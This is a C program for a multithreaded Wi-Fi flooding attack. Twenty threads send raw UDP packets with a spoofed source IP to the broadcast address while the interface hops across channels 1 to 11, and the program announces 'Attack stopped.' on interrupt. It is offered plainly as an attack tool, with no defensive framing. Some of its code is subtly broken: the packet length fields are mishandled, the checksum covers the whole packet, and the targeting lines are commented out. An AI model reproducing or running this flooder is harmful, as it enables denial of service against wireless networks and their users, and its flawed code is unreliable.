 #include <stdio.h>
 #include <stdlib.h>
 #include <string.h>
 #include <unistd.h>
 #include <pthread.h>
 #include <arpa/inet.h>
 #include <netinet/ip.h>
 #include <netinet/udp.h>
 #include <sys/socket.h>
 #include <linux/if_packet.h>
 #include <net/if.h>
 #include <sys/ioctl.h>
 #include <time.h>
 #include <signal.h>
 #include <linux/wireless.h>

 #define MAX_THREADS 20
 #define PAYLOAD_SIZE 1400
 #define CHANNEL_HOP_INTERVAL 500000 // microseconds (0.5 seconds)

 volatile sig_atomic_t running = 1;
 int sock;
 char interface[IFNAMSIZ] = "wlp0s20f3"; // Change to your Wi-Fi interface

 void sigint_handler(int signum) {
     running = 0;
     printf("\nAttack stopped.\n");
     close(sock);
 }

 unsigned short checksum(unsigned short *ptr, int nbytes) {
    long sum;
    unsigned short oddbyte;
    short answer;

    sum = 0;
    while (nbytes > 1) {
        sum += *ptr++;
        nbytes -= 2;
    }
    if (nbytes == 1) {
        oddbyte = 0;
        *((u_char *)&oddbyte) = *(u_char *)ptr;
        sum += oddbyte;
    }

    sum = (sum >> 16) + (sum & 0xffff);
    sum = sum + (sum >> 16);
    answer = ~sum;
    return (answer);
}

 void set_channel(int channel) {
     struct iwreq wrq;
     memset(&wrq, 0, sizeof(struct iwreq));
     strncpy(wrq.ifr_name, interface, IFNAMSIZ);
     wrq.u.freq.m = channel;
     wrq.u.freq.e = 0;
     wrq.u.freq.i = 0;
     if (ioctl(sock, SIOCSIWFREQ, &wrq) < 0) {
         perror("ioctl(SIOCSIWFREQ) failed");
     }
 }

 void *attack_thread(void *arg) {
     char *target_bssid = (char *)arg;
     struct sockaddr_ll sin;
     char packet[sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE];
     struct iphdr *iph = (struct iphdr *)packet;
     struct udphdr *udph = (struct udphdr *)(packet + sizeof(struct iphdr));
     char *payload = packet + sizeof(struct iphdr) + sizeof(struct udphdr);
     int one = 1;
     const int *val = &one;

    //  if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, val, sizeof(one)) < 0) {
    //      perror("setsockopt failed");
    //      pthread_exit(NULL);
    //  }

     memset(&sin, 0, sizeof(struct sockaddr_ll));
     sin.sll_family = AF_PACKET;
     sin.sll_ifindex = if_nametoindex(interface);
     sin.sll_halen = 6;
     //sin.sll_addr = target_bssid; // Use this to target specific BSSID
     //memcpy(sin.sll_addr, target_bssid, 6);

     memset(payload, 'A', PAYLOAD_SIZE);

     iph->ihl = 5;
     iph->version = 4;
     iph->tos = 0;
     iph->tot_len = sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE;
     iph->id = htonl(rand() % 65535);
     iph->frag_off = 0;
     iph->ttl = 64;
     iph->protocol = IPPROTO_UDP;
     iph->check = 0;
     iph->saddr = inet_addr("192.168.1.100"); // Spoof source IP
     iph->daddr = inet_addr("255.255.255.255"); // Broadcast

     udph->source = htons(rand() % 65535);
     udph->dest = htons(rand() % 65535);
     udph->len = htons(sizeof(struct udphdr) + PAYLOAD_SIZE);
     udph->check = 0;

     iph->check = checksum((unsigned short *)packet, iph->tot_len);

     while (running) {
         if (sendto(sock, packet, iph->tot_len, 0, (struct sockaddr *)&sin, sizeof(sin)) < 0) {
             perror("sendto failed");
         }
         usleep(rand() % 5000);
     }

     pthread_exit(NULL);
 }

 int main(int argc, char *argv[]) {
     sock = socket(AF_PACKET, SOCK_RAW, IPPROTO_RAW);
     if (sock < 0) {
         perror("Socket creation failed");
         return 1;
     }

     pthread_t threads[MAX_THREADS];
     int i;

     srand(time(NULL));
     signal(SIGINT, sigint_handler);

     for (i = 0; i < MAX_THREADS; i++) {
         if (pthread_create(&threads[i], NULL, attack_thread, NULL) != 0) {
             perror("Thread creation failed");
             return 1;
         }
     }

     // Channel hopping
     int channel = 1;
     while(running){
         set_channel(channel);
         channel = (channel % 11) + 1; // Cycle through channels 1-11
         usleep(CHANNEL_HOP_INTERVAL);
     }

     for (i = 0; i < MAX_THREADS; i++) {
         pthread_join(threads[i], NULL);
     }

     return 0;
 }